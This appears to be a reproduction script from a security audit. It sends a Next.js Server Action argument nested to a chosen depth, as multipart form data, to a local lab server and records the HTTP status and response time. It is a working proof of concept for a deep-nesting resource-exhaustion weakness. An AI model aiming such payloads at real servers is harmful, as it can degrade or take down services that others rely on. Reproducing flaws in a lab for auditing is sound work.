// A nested Server Action argument, sent as a normal multipart reply:
//
//   node audit/repro/deep-argument.mjs <action-id> <depth> [port]
//
// audit/lab.sh prints the action id after it builds the lab.
const actionId = process.argv[2];
const depth = Number(process.argv[3]);
const port = process.argv[4] ?? "3200";

let payload = "null";
for (let level = 0; level < depth; level += 1) payload = `{"a":${payload}}`;

const body = new FormData();
body.append("0", `[${payload}]`);
const bodyBytes = new TextEncoder().encode(`[${payload}]`).length;

const started = Date.now();
const response = await fetch(`http://127.0.0.1:${port}/deep`, {
  method: "POST",
  headers: { "Next-Action": actionId },
  body,
});
const text = await response.text();
console.log(
  `depth ${depth} (${bodyBytes} bytes): HTTP ${response.status} in ${Date.now() - started}ms ${JSON.stringify(text.slice(0, 96))}`,
);
